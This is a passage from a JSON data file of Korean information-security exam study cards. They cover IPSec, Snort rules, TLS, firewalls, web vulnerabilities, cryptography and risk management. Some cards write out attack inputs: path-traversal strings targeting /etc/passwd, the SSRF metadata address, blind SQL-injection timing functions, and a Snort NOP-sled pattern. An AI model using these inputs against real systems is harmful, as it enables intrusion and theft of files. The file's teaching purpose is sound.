        "• <code>터널 모드(Tunnel Mode)</code>: 원본 패킷 전체(원본 IP 헤더 포함)를 암호화하고 새로운 외부 IP 헤더를 덧붙임. 게이트웨이 간 통신(Site-to-Site VPN)에 필수 적용.",
        "<strong>IKE (Internet Key Exchange, UDP 500):</strong> ISAKMP 프레임워크와 Diffie-Hellman 키 교환을 기반으로 양단 간 SA(Security Association) 및 세션 암호키를 자동 협상."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "Snort 침입탐지 규칙(Rule) 문법 및 옵션 체계",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>Snort 룰 기본 구조:</strong> <code>[Rule Header] ([Rule Options])</code>",
        "• Header: <code>[Action] [Protocol] [Src IP] [Src Port] [Direction] [Dst IP] [Dst Port]</code>",
        "• 예시: <code>alert tcp any any -> 192.168.1.100 80 (...)</code>",
        "<strong>주요 Rule Action:</strong> alert(경고 발생 후 기록), log(패킷 로깅), pass(패킷 무시), drop(패킷 차단 및 드롭, 인라인 모드).",
        "<strong>핵심 Rule Options:</strong>",
        "• <code>msg:\"메시지\";</code>: 경고 발생 시 출력될 텍스트 설명.",
        "• <code>content:\"문자열\";</code>: 패킷 페이로드에서 탐지할 패턴. 바이너리 16진수 바이트는 <code>|90 90 90|</code>처럼 파이프 기호로 표기.",
        "• <code>nocase;</code>: 대소문자 구분 없이 매칭.",
        "• <code>offset / depth</code>: 패킷 페이로드 시작점 기준 검사 시작 위치(offset) 및 검사할 바이트 범위(depth).",
        "• <code>distance / within</code>: 이전 content 패턴 매칭 성공 지점 기준 상대적 시작 간격(distance) 및 검사 범위(within).",
        "• <code>sid:숫자;</code>: 규칙 고유 식별자 (999 이하: 시스템 예약, 1,000,000 이상: 사용자 정의 규칙)."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "무선 LAN 암호화 프로토콜(WEP·WPA·WPA2·WPA3) 및 DNSSEC",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>무선 LAN 보안 표준의 발전:</strong>",
        "• <code>WEP</code>: RC4 스트림 암호 및 24비트 짧은 IV 사용. 동일 IV 빈번 재사용으로 FMS 공격에 의해 수분 내 키 탈취 취약 (사용 금지).",
        "• <code>WPA</code>: WEP 취약점 임시 보완. 패킷마다 키를 동적으로 교체하는 TKIP(Temporal Key Integrity Protocol) 채택.",
        "• <code>WPA2</code>: IEEE 802.11i 표준. 강력한 블록 암호인 AES-CCMP를 도입하여 군사 등급의 무선 암호화 제공. 4-Way Handshake 도청 시 오프라인 사전 공격 취약점 존재.",
        "• <code>WPA3</code>: 최신 표준. SAE(Simultaneous Authentication of Equals, 동등동시인증) 핸드셰이크를 적용하여 오프라인 사전 대입 및 재전송 공격을 원천 차단.",
        "<strong>DNS 캐시 포이즈닝 & DNSSEC:</strong>",
        "• DNS 캐시 포이즈닝: Recursive DNS 서버에 가짜 IP 응답을 주입하여 사용자를 피싱 사이트로 유도.",
        "• DNSSEC(Domain Name System Security Extensions): DNS 응답 데이터에 공개키 기반 전자서명(RRSIG, DNSKEY, DS 레코드)을 부착하여 위·변조 방지 및 송신처 신뢰성 검증."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "SSL/TLS 핸드셰이크 구조 및 IPSec VPN vs SSL VPN 비교",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>SSL/TLS의 위치:</strong> 전송계층(TCP)과 응용계층 사이에서 응용 데이터를 암호화하는 세션 계층 프로토콜. HTTP(443), SMTP(465/587), LDAPS(636), FTPS 등에 적용. TLS 1.2까지 RSA 키교환 방식이 쓰였고, TLS 1.3은 핸드셰이크를 1-RTT(재개 시 0-RTT)로 단축하고 RSA 키교환·RC4·SHA-1·CBC 계열 취약 조합을 제거.",
        "<strong>TLS 1.2 핸드셰이크:</strong> ClientHello(지원 Cipher Suite, Client Random) → ServerHello(선택 Cipher Suite, Server Random) + Certificate + ServerKeyExchange + ServerHelloDone → ClientKeyExchange(Pre-Master Secret 전달) → ChangeCipherSpec → Finished. 이후 도출한 대칭 세션키로 암호화 통신.",
        "<strong>키 도출:</strong> Client Random + Server Random + Pre-Master Secret을 PRF로 조합해 Master Secret을 만들고, 다시 세션키(암호화 키·MAC 키·IV)를 생성. 세션 재개는 Session ID 또는 Session Ticket으로 핸드셰이크를 생략.",
        "<strong>레코드 계층 처리 순서:</strong> 단편화 → 압축(CRIME 취약점 때문에 비활성 권장) → MAC(HMAC) → 암호화. 최근에는 암호화와 무결성을 한 번에 처리하는 <code>AEAD</code>(AES-GCM, ChaCha20-Poly1305) 사용.",
        "<strong>대표 취약점:</strong> <code>POODLE</code>(SSL 3.0 다운그레이드 후 CBC 패딩 오라클), <code>Heartbleed</code>(하트비트 확장 길이 검증 누락으로 서버 메모리 64KB 유출·개인키 탈취), <code>BEAST</code>(CBC IV 예측), <code>FREAK/Logjam</code>(약한 수출용 키·DH 파라미터), <code>CRIME/BREACH</code>(압축 부채널), <code>Lucky13</code>(MAC 타이밍). 대응: TLS 1.2 이상 강제, HSTS, 안전한 Cipher Suite 고정, 정기 패치.",
        "<strong>IPSec VPN:</strong> 네트워크 계층(L3)에서 동작하여 IP 패킷 전체를 보호. <code>사이트-투-사이트</code>(지사-본사 게이트웨이 간)와 원격 접속에 모두 사용하며, 단말에 클라이언트 SW가 필요하고 NAT 환경에서는 <code>NAT-T(UDP 4500)</code>가 필요. AH(인증·무결성, NAT 불가) / ESP(암호화+인증) 프로토콜과 전송 모드(호스트 간, 원 IP 헤더 유지)·터널 모드(게이트웨이 간, 패킷 전체 캡슐화)로 구성.",
        "<strong>SSL VPN:</strong> 4~7계층에서 443 포트로 동작하여 방화벽·NAT 통과가 쉽고, 브라우저만으로 접속(Clientless)하거나 Thin/Thick 클라이언트로 특정 응용만 터널링. 개인 단말(BYOD)·재택근무에 적합하나 네트워크 전체 보호는 불가하고 웹 취약점에 그대로 노출되는 한계.",
        "<strong>키 관리:</strong> IKE Phase 1(Main/Aggressive 모드, ISAKMP SA 협상) → Phase 2(Quick 모드, IPSec SA 협상). <code>PFS</code>를 적용하면 Phase 2마다 새 DH 교환으로 세션키를 생성해 장기키 노출 시 과거 트래픽 복호화를 차단."
      ]
    },
    {
      "type": "content",
      "category": "network",
      "category_name": "네트워크 보안",
      "title": "방화벽 세대별 유형·DMZ 구성 및 IDS/IPS·NAC 네트워크 접근통제",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>방화벽 세대:</strong> 1세대 <code>패킷 필터링</code>(IP·Port ACL, 스테이트리스) → 2세대 <code>상태 기반(Stateful Inspection)</code>(세션 테이블로 연결 상태 추적, 비대칭 라우팅·단편화 우회 방어) → 3세대 <code>애플리케이션 프록시</code>(응용별 프록시) → 4세대 <code>NGFW</code>(DPI, IPS, 애플리케이션 제어, SSL 복호화, 사용자 인지).",
        "<strong>패킷 필터링의 한계:</strong> IP 스푸핑·소스 라우팅, 단편화·IP 옵션 악용, 응용 계층 공격과 악성 페이로드 탐지 불가, 스테이트리스이므로 ACK 위조 통과.",
        "<strong>프록시 방화벽:</strong> 내부와 외부 사이에서 연결을 대신 수립(중계)하여 내부 IP 은닉, 응용별 로깅·캐시·인증 수행. 대신 세션 부하로 성능이 저하되고 응용별 프록시를 각각 구현해야 함.",
        "<strong>DMZ(비무장지대):</strong> 외부에 공개하는 웹·메일·DNS 서버를 내부망과 분리 배치. 구성: 외부 → 스크리닝 라우터 → 외부 방화벽 → DMZ → 내부 방화벽 → 내부망. DMZ 서버 침해 시에도 내부망 2차 방어선 유지.",
        "<strong>IDS vs IPS:</strong> <code>IDS</code>는 미러링(TAP/SPAN)으로 사본을 분석해 경보만 발생(수동, 오탐이 서비스에 영향 없음), <code>IPS</code>는 인라인으로 배치되어 악성 트래픽을 즉시 차단(능동, 오탐 시 정상 서비스 차단 위험).",
        "<strong>탐지 방식:</strong> <code>오용(시그니처) 탐지</code>는 알려진 공격 패턴과 비교하므로 오탐이 적고 신규·변종 공격은 탐지 불가, <code>이상(행위) 탐지</code>는 정상 프로파일에서 벗어난 행위를 탐지해 신규 공격은 잡지만 오탐이 많음. 실무는 두 방식을 병행하는 하이브리드.",
        "<strong>NAC (Network Access Control):</strong> 단말이 네트워크에 접속하기 전에 백신·패치·OS 버전 등 보안 상태를 검사하여 허용·격리·치료 VLAN으로 분기. 비인가 단말의 내부망 접속을 원천 차단.",
        "<strong>802.1X 구성요소:</strong> <code>Supplicant</code>(단말 인증 클라이언트) · <code>Authenticator</code>(스위치·무선 AP, EAP 중계) · <code>Authentication Server</code>(RADIUS, 실제 인증 판정). EAP 방식으로 EAP-TLS(상호 인증서), PEAP/EAP-TTLS(서버 인증서+내부 인증) 사용."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "SQL Injection 취약점 유형별 분석 및 시큐어코딩",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>SQL Injection 원리:</strong> 검증되지 않은 외부 입력값이 데이터베이스 쿼리 구조를 변조하여 인가되지 않은 데이터 조회/수정/삭제를 수행하는 취약점.",
        "<strong>공격 유형 4대 분류:</strong>",
        "• <code>In-Band (Error-Based)</code>: DB 에러 메시지에 시스템 정보나 데이터가 노출되는 취약점 악용.",
        "• <code>In-Band (Union-Based)</code>: UNION 연산자를 이용해 원래 쿼리에 공격자 쿼리를 결합. (컬럼 개수와 데이터 타입 일치 필수).",
        "• <code>Inferential (Boolean-Based Blind)</code>: 에러 메시지가 없을 때, 참/거짓 조건문(1=1 / 1=2)에 따른 페이지 응답 차이를 이용해 한 글자씩 추출.",
        "• <code>Inferential (Time-Based Blind)</code>: 응답 내용이 동일할 때, sleep() 또는 benchmark() 함수로 지연 시간을 유발하여 참/거짓 판단.",
        "<strong>시큐어코딩 최우선 원칙:</strong> 파라미터화된 쿼리(PreparedStatement) 사용. 입력값이 쿼리 문법으로 해석되지 않고 순수 데이터 리터럴로만 바인딩되도록 강제."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "XSS(Cross-Site Scripting) 3대 유형 및 브라우저 보안 헤더",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>XSS 개념:</strong> 공격자가 웹 페이지에 악성 스크립트를 삽입하여 희생자의 브라우저에서 실행되도록 유도, 세션 쿠키 탈취 또는 악성 행위 유발.",
        "<strong>XSS 3대 유형:</strong>",
        "• <code>Stored XSS (저장형)</code>: 게시판, 댓글 등 DB에 악성 스크립트가 저장되어 열람하는 모든 불특정 다수에게 자동 실행됨 (파급력 최상).",
        "• <code>Reflected XSS (반사형)</code>: 검색어 등 URL 파라미터에 스크립트를 포함시켜 악성 링크 클릭 시 서버가 그대로 반사 출력함.",
        "• <code>DOM-Based XSS</code>: 서버를 거치지 않고 브라우저 단 자바스크립트가 DOM 환경(document.location, innerHTML)을 조작하여 실행됨.",
        "<strong>방어 기법:</strong>",
        "• HTML Entity 인코딩: <code>&lt; &gt; &amp; &quot; &#x27;</code> 문자로 치환 출력.",
        "• 쿠키 보호: <code>HttpOnly</code> 플래그를 쿠키에 설정하여 자바스크립트의 document.cookie 접근 원천 차단.",
        "• <code>CSP (Content Security Policy)</code>: 스크립트 실행 출처를 화이트리스트로 제한."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "CSRF vs SSRF 메커니즘 비교 및 위조 요청 방어",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>CSRF (Cross-Site Request Forgery):</strong> 로그인된 정상 사용자의 브라우저 권한을 도용하여 사용자가 의도하지 않은 상태 변경 요청(패스워드 변경, 계좌 이체 등)을 서버로 강제 전송시키는 공격.",
        "• CSRF 방어: 일회성 <code>CSRF Token</code> 검증, 쿠키의 <code>SameSite</code> 속성을 Strict 또는 Lax로 설정, 재인증(CAPTCHA, 2차 비밀번호) 요구.",
        "<strong>SSRF (Server-Side Request Forgery):</strong> 공격자가 취약한 웹 서버를 중간 프록시로 악용하여, 외부에서 직접 접근할 수 없는 내부 인트라넷 시스템, 클라우드 메타데이터 API(169.254.169.254) 등으로 비정상 요청을 전송시키는 공격.",
        "• SSRF 방어: 서버가 외부 URL 호출 시 사설 IP 대역(10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 127.0.0.1) 요청을 원천 차단하는 화이트리스트 적용."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "파일 업로드/다운로드 취약점 및 경로 조작(Path Traversal)",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>파일 업로드 취약점 방어 3대 원칙:</strong>",
        "1. <code>화이트리스트 확장자 검증</code>: jpg, png, pdf 등 허용할 확장자만 엄격히 허용 (블랙리스트 검증은 .php5, .phtml, .jspx 등으로 우회 가능).",
        "2. <code>파일명 무작위 난수화</code>: 업로드된 원본 파일명을 버리고 UUID 등으로 난수화하여 저장.",
        "3. <code>실행 권한(No-Exec) 박탈 및 웹 루트 격리</code>: 업로드 전용 디렉토리에서 스크립트 실행 엔진 연동 해제, 웹 루트 외부 저장.",
        "<strong>경로 조작 (Path Traversal / Directory Traversal):</strong>",
        "• 공격자가 파일 다운로드 파라미터에 <code>../</code> 또는 URL 인코딩된 <code>%2e%2e%2f</code> 등을 삽입하여 상위 시스템 디렉토리의 기밀 파일(/etc/passwd, web.xml)을 탈취.",
        "• 방어책: 경로 조작 문자 필터링 및 <code>getCanonicalPath()</code>를 사용하여 정규화된 절대 경로가 허용된 다운로드 루트 내에 존재하는지 엄격히 대조."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "데이터베이스 암호화 방식(API·Plug-In·TDE) 및 접근 통제",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>DB 암호화 3대 구축 방식 비교:</strong>",
        "• <code>API 방식</code>: 애플리케이션 레벨에서 암·복호화 모듈을 호출하여 DB로 전송. 장점: DB 서버 부하 분산, 네트워크 구간 암호화. 단점: 애플리케이션 소스코드 수정 불가피.",
        "• <code>Plug-In 방식</code>: DBMS 엔진 내부의 플러그인 또는 트리거/뷰를 통해 암·복호화 수행. 장점: 애플리케이션 소스 수정 최소화. 단점: DB 서버에 암호화 연산 부하 집중.",
        "• <code>TDE (Transparent Data Encryption, 투명한 데이터 암호화)</code>: DBMS 저장소 파일 레벨에서 자동으로 블록 단위 암호화. 장점: 소스 수정 전혀 없음, 인덱스 검색 성능 유지. 단점: 메모리 적재 시 평문이므로 메모리 덤프 취약.",
        "<strong>DB 접근 통제 기법:</strong> DAC(테이블 소유자 기반 GRANT/REVOKE), MAC(보안 라벨 기반 강제 통제), RBAC(업무 역할별 권한 그룹 매핑)."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "전자상거래 SET 프로토콜·전자봉투 및 이메일 보안 3총사",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>SET (Secure Electronic Transaction) 이중 서명(Dual Signature):</strong>",
        "• 소비자가 전자상거래 결제 시 '주문 정보(OI)'와 '결제 정보(PI)'를 각각 분리 해시한 뒤, 두 해시값을 결합하여 전자서명을 생성함.",
        "• 효과: 상점은 주문 정보만 열람할 수 있고 카드번호는 볼 수 없으며, 카드사는 결제 정보만 열람하고 상품 상세 목록은 알 수 없음.",
        "<strong>전자봉투 (Digital Envelope):</strong> 대용량 본문은 빠른 대칭키(세션키)로 암호화하고, 그 세션키를 수신자의 공개키로 암호화하여 본문과 함께 전송하는 하이브리드 암호 기법.",
        "<strong>이메일 스푸핑 방어 3대 표준:</strong>",
        "• <code>SPF (Sender Policy Framework)</code>: 도메인 DNS TXT 레코드에 해당 도메인에서 메일을 발송할 수 있는 합법적 메일 서버 IP 목록을 등록.",
        "• <code>DKIM (DomainKeys Identified Mail)</code>: 발신 서버가 이메일 헤더에 전자서명을 첨부하고, 수신자가 발신 도메인의 DNS 공개키로 서명을 검증하여 위·변조 방지.",
        "• <code>DMARC</code>: SPF 및 DKIM 검증 실패 시 메일을 격리(Quarantine)하거나 수신 거부(Reject)하도록 송신 도메인 관리자가 정책을 수립."
      ]
    },
    {
      "type": "content",
      "category": "app",
      "category_name": "애플리케이션 보안",
      "title": "SW 개발 보안 생명주기·시큐어코딩 7대 원칙 및 OWASP Top 10",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>SW 개발 보안:</strong> 개발 생명주기(SDLC)의 각 단계에 보안 활동을 내재화하여 구현 이후가 아니라 설계·구현 단계에서 취약점을 제거하는 접근. 요구사항 분석 → 설계 → 구현 → 시험 → 배포·운영.",
        "<strong>단계별 활동:</strong> 요구사항(보안 요구사항·법규 식별), 설계(<code>위협 모델링 STRIDE</code>, 위험 분석, 보안 아키텍처), 구현(시큐어코딩·코드 리뷰·정적 분석 <code>SAST</code>), 시험(동적 분석 <code>DAST</code>·모의해킹·퍼징), 운영(취약점 점검·패치, <code>SCA</code>로 오픈소스 컴포넌트 추적).",
        "<strong>시큐어코딩 7대 원칙:</strong> ① 입력 데이터 검증 및 표현(검증·인코딩) ② 보안 기능(인증·접근통제·암호화의 올바른 구현) ③ 시간 및 상태(경쟁조건·TOCTOU) ④ 에러 처리(오류 메시지에 시스템 정보 노출 금지) ⑤ 코드 오류(형 변환·자원 반환 누락·NULL 역참조) ⑥ 캡슐화(디버그 코드·민감 정보 노출 금지) ⑦ API 오용(취약 API 사용 금지).",
        "<strong>OWASP Top 10 (2021):</strong> <code>A01</code> 접근통제 취약점 → <code>A02</code> 암호화 실패 → <code>A03</code> 인젝션 → <code>A04</code> 안전하지 않은 설계 → <code>A05</code> 보안 설정 오류 → <code>A06</code> 취약하거나 오래된 컴포넌트 → <code>A07</code> 식별·인증 실패 → <code>A08</code> 소프트웨어·데이터 무결성 실패 → <code>A09</code> 보안 로깅·모니터링 실패 → <code>A10</code> SSRF.",
        "<strong>보안 설계 원칙:</strong> 최소 권한, 직무분리, 심층 방어, 완전 중재(모든 접근은 매번 검사), 최소 공통 메커니즘, 실패 안전(Fail-Safe), 심리적 수용성. 인가 검사는 반드시 서버 측에서 수행(클라이언트 측 검증은 우회 가능).",
        "<strong>취약점 점검 도구 구분:</strong> <code>SAST</code>(소스 기반 정적 분석 — 조기 발견, 오탐 많음), <code>DAST</code>(실행 중 애플리케이션 동적 분석 — 실제 악용 가능성 확인), <code>IAST</code>(계측 기반), <code>SCA</code>(라이브러리·의존성 취약점 및 SBOM 관리).",
        "<strong>구현 예시:</strong> SQL은 <code>PreparedStatement</code>(바인딩 변수)로 처리, 입력은 화이트리스트 검증, 출력은 컨텍스트별 인코딩, 비밀번호는 솔트+Key Stretching 해시, 난수는 <code>SecureRandom</code>, 비밀키 하드코딩 금지(설정·KMS 분리)."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "정보보안 일반·암호학",
      "title": "대칭키 암호 알고리즘 구조(Feistel vs SPN) 및 표준 암호",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>대칭키 기본 개념:</strong> 암호화키와 복호화키가 동일한 암호 시스템. 연산 속도가 매우 빠르나 키 분배 및 관리가 어려움 (N명 간 필요한 키 수: N(N-1)/2).",
        "<strong>구조적 분류:</strong>",
        "• <code>Feistel 구조</code>: 평문 블록을 좌우(L/R) 둘로 분할하여 라운드 함수를 거친 뒤 스왑. 역함수가 불필요하여 암·복호화 구조가 완전히 동일함. 알고리즘: DES, 3DES, SEED.",
        "• <code>SPN (Substitution-Permutation Network) 구조</code>: 혼돈을 위한 치환(S-Box)과 확산을 위한 순열(P-Box)을 반복. 고속 병렬 처리에 유리하나 복호화 시 역함수 구현 필수. 알고리즘: AES, ARIA.",
        "<strong>주요 표준 대칭키 알고리즘:</strong>",
        "• <code>DES</code>: 64비트 블록, 56비트 키 길이 (취약하여 퇴출).",
        "• <code>AES (Rijndael)</code>: 128비트 고정 블록, 128/192/256비트 키 길이, 라운드 수 10/12/14회. 전 세계 표준.",
        "• <code>국산 표준</code>: SEED(KISA 개발, 128비트, Feistel), ARIA(국정원 개발, 128비트, SPN), LEA(초경량 고속 블록 암호)."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "정보보안 일반·암호학",
      "title": "블록 암호 운영 모드 5종(ECB·CBC·CFB·OFB·CTR) 비교",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>블록 암호 운영 모드 비교 분석:</strong>",
        "• <code>ECB (Electronic Codebook)</code>: 각 블록을 독립적으로 암호화. 초기화벡터(IV) 불필요. 단점: 동일한 평문 블록이 항상 동일한 암호문 블록으로 변환되어 데이터 패턴이 그대로 노출됨 (보안 취약, 사용 금지).",
        "• <code>CBC (Cipher Block Chaining)</code>: 각 평문 블록을 이전 단계 암호문 블록과 XOR 연산 후 암호화. 첫 블록에 무작위 IV 필수. 한 블록의 에러가 다음 블록까지 2개 블록에 전파됨.",
        "• <code>CFB (Cipher Feedback)</code>: 이전 암호문 블록을 암호화한 뒤 평문과 XOR 연산하여 스트림 암호처럼 동작.",
        "• <code>OFB (Output Feedback)</code>: 암호화 함수의 출력값을 다음 암호화 입력으로 피드백. 전송 중 비트 에러가 다른 블록으로 전파되지 않음.",
        "• <code>CTR (Counter Mode)</code>: 1씩 증가하는 카운터 값을 암호화한 뒤 평문과 XOR. 완벽한 병렬 처리가 가능하여 최신 고속 통신(IPSec, WPA2)에서 표준으로 채택."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "정보보안 일반·암호학",
      "title": "공개키 암호(RSA·ECC) 및 단방향 해시 함수의 3대 안전성",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>공개키 암호 알고리즘:</strong> 암호화키(공개키)와 복호화키(개인키)가 상이. 키 분배가 용이하나 대칭키에 비해 연산 속도가 느림. N명 간 필요한 키 수: 2N개.",
        "• <code>RSA</code>: 거대한 두 소수의 곱을 구하기는 쉬우나, 이를 소인수분해하기는 극도로 어렵다는 수학적 난해성에 기반.",
        "• <code>ECC (Elliptic Curve Cryptography)</code>: 타원곡선 상의 이산대수 문제 기반. 256비트 키 길이로 RSA 3,072비트 급의 안전성을 제공하여 모바일 및 경량 환경에 최적화.",
        "<strong>단방향 해시 함수의 3대 보안 특성:</strong>",
        "1. <code>제1 역상 저항성 (Pre-image Resistance)</code>: 주어진 해시값 h에 대해, H(x) = h를 만족하는 원본 x를 찾는 것이 계산상 불가능해야 함.",
        "2. <code>제2 역상 저항성 (Second Pre-image Resistance)</code>: 특정 입력 x가 주어졌을 때, H(x) = H(y)이고 x ≠ y를 만족하는 또 다른 입력 y를 찾는 것이 계산상 불가능해야 함.",
        "3. <code>충돌 저항성 (Collision Resistance)</code>: H(x) = H(y)를 만족하는 임의의 서로 다른 두 입력쌍 (x, y)를 찾는 것이 계산상 불가능해야 함 (생일 공격 방어)."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "정보보안 일반·암호학",
      "title": "전자서명·PKI 구조 및 비밀번호 단방향 저장 안전성",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>전자서명(Digital Signature) 3대 보장 기능:</strong>",
        "• <code>송신처 인증</code>: 송신자의 개인키로 서명하므로 진정한 작성자임을 증명.",
        "• <code>무결성</code>: 본문 내용이 위·변조되지 않았음을 수신자가 공개키 검증으로 입증.",
        "• <code>부인 방지 (Non-repudiation)</code>: 송신자가 메시지를 전송한 사실을 사후에 부인할 수 없음.",
        "<strong>인증서 유효성 검증 방식:</strong>",
        "• <code>CRL (Certificate Revocation List)</code>: 인증기관이 주기적으로 발행하는 폐지된 인증서 목록. 단점: 실시간 폐지 상태 반영 지연, 파일 다운로드 부하.",
        "• <code>OCSP (Online Certificate Status Protocol)</code>: 클라이언트가 실시간으로 OCSP 서버에 단일 인증서의 유효 여부(Good, Revoked, Unknown)를 조회.",
        "<strong>안전한 비밀번호 해시 저장 기법:</strong>",
        "• 단순 고속 해시(MD5, SHA-256) 단독 사용 금지 (GPU 기반 레인보우 테이블 공격 취약).",
        "• <code>솔팅(Salting)</code>: 사용자마다 128비트 이상의 무작위 난수 Salt를 생성하여 결합.",
        "• <code>키 스트레칭(Key Stretching)</code>: 해시 연산을 수만 번 이상 반복 반복하여 브루트포스 속도 저하. 표준 알고리즘: <code>PBKDF2, bcrypt, scrypt, Argon2</code>."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "정보보안 일반·암호학",
      "title": "보안 모델 비교(BLP 기밀성 vs Biba 무결성 vs 만리장성)",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>BLP (Bell-LaPadula) 모델 - 기밀성 최우선 군사 모델:</strong>",
        "• <code>단순 보안 속성 (No Read Up)</code>: 주체는 자신보다 높은 보안 등급의 객체를 읽을 수 없음.",
        "• <code>*(스타) 보안 속성 (No Write Down)</code>: 주체는 자신보다 낮은 보안 등급의 객체에 데이터를 쓸 수 없음 (상위 기밀 정보가 하위 등급으로 누설 차단).",
        "<strong>Biba 모델 - 무결성 최우선 상업 모델:</strong>",
        "• <code>단순 무결성 속성 (No Read Down)</code>: 주체는 자신보다 낮은 무결성 등급의 객체를 읽을 수 없음 (오염된 데이터 수신 차단).",
        "• <code>*(스타) 무결성 속성 (No Write Up)</code>: 주체는 자신보다 높은 무결성 등급의 객체에 데이터를 쓸 수 없음 (상위 신뢰 데이터 오염 방지).",
        "<strong>Clark-Wilson 모델:</strong> 잘 형성된 트랜잭션(Well-formed Transaction)과 엄격한 직무 분리(Separation of Duties)를 통해 기업 회계 및 금융 무결성 보장.",
        "<strong>만리장성(Chinese Wall / Brewer-Nash) 모델:</strong> 이해관계 상충(Conflict of Interest)을 방지하기 위해, 사용자의 이전 접근 이력에 따라 충돌 집합에 속한 타 경쟁사의 데이터 접근을 동적으로 차단하는 상업 윤리 모델."
      ]
    },
    {
      "type": "content",
      "category": "crypto",
      "category_name": "정보보안 일반·암호학",
      "title": "키 교환(Diffie-Hellman)·HMAC 및 해시 함수 취약점(SHA-1·MD5)",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>Diffie-Hellman 키 교환:</strong> 이산대수 문제에 기반해 사전 공유 비밀 없이 세션키를 합의. 소수 p와 원시근 g를 공개하고 각자의 개인키 a, b로 A=g^a mod p, B=g^b mod p를 교환한 뒤 K=B^a=A^b=g^(ab) mod p를 계산. 키 자체는 전송되지 않음.",
        "<strong>DH 취약점과 대응:</strong> 인증이 없어 중간자 공격(MITM)에 노출되므로 인증서·전자서명으로 상대를 검증해야 함. 512~1024비트 약한 파라미터는 <code>Logjam</code> 공격으로 붕괴(2048비트 이상 권장), 정적 DH는 순방향 비밀성이 없어 <code>DHE/ECDHE</code>(임시 키)를 사용.",
        "<strong>HMAC 구조:</strong> <code>HMAC(K, M) = H((K⊕opad) ‖ H((K⊕ipad) ‖ M))</code>. 해시 함수에 비밀키를 결합해 무결성과 송신자 인증을 동시에 제공하며, 단순 H(K‖M) 방식의 <code>길이 확장 공격(Length Extension)</code>에 안전.",
        "<strong>MAC vs 전자서명:</strong> MAC은 대칭키를 공유하므로 제3자 검증과 부인방지가 불가능(당사자 모두 생성 가능), 전자서명은 개인키로 서명하고 공개키로 검증하여 부인방지와 제3자 검증이 가능.",
        "<strong>해시 함수 3대 안전성:</strong> 역상 저항성(해시값으로 원문을 찾기 불가), 제2역상 저항성(주어진 x에 대해 H(x)=H(y)인 y를 찾기 불가), 충돌 저항성(임의의 서로 다른 x, y로 충돌을 찾기 불가).",
        "<strong>생일 공격(Birthday Attack):</strong> n비트 해시에서 약 2^(n/2)번 시도로 충돌을 찾을 수 있음. MD5(128비트)는 2004년 이후 실충돌이 가능해 악성 인증서 위조(Flame)에 악용되었고, SHA-1(160비트)도 2017년 <code>SHAttered</code>로 실충돌이 공개되어 사용 금지. <code>SHA-256/512, SHA-3</code> 권장.",
        "<strong>해시 활용:</strong> 무결성 검증(다운로드 파일 체크섬), 전자서명(원문을 해시한 뒤 서명 — 속도·길이 고정), 비밀번호 저장(솔트 + PBKDF2/bcrypt/Argon2), HMAC. 비밀번호는 절대 단순 MD5/SHA-1로 저장하지 않음."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "위험관리 프로세스 및 정량적·정성적 위험분석 기법",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>위험(Risk)의 구성 3요소:</strong> 자산(Asset) × 위협(Threat) × 취약점(Vulnerability).",
        "<strong>정량적 위험분석 핵심 공식:</strong>",
        "• <code>SLE (단일손실예상액)</code> = 자산가치(AV) × 노출계수(EF, %)",
        "• <code>ALE (연간손실예상액)</code> = SLE × ARO (연간발생빈도)",
        "• 통제 대책의 비용편익(CBA) = 통제 전 ALE - 통제 후 ALE - 통제 연간비용 (0보다 커야 도입 타당).",
        "<strong>정성적 위험분석 기법:</strong>",
        "• <code>델파이법 (Delphi)</code>: 전문가 그룹에게 익명 설문지를 반복 배포하여 편견 없이 합의 도출.",
        "• <code>시나리오법</code>: 발생 가능한 침해 시나리오를 구성하여 예상 손실을 정성 평가.",
        "• <code>순위결정법</code>: 위험의 상대적 우선순위만을 서열화하는 신속한 방식."
      ]
    },
    {
      "type": "content",
      "category": "law",
      "category_name": "정보보안 관리·법률",
      "title": "위험 처리 4대 전략 및 재해복구계획(BCP/DRP)",
      "badge": "내용별 핵심정리",
      "points": [
        "<strong>위험 처리 4대 전략:</strong>",
        "• <code>위험 감소 (Reduction)</code>: 보안 통제 및 솔루션을 도입하여 위험 수준을 DOA 이하로 낮춤.",
        "• <code>위험 회피 (Avoidance)</code>: 위험이 따르는 사업 영역이나 서비스를 중단/철수.",
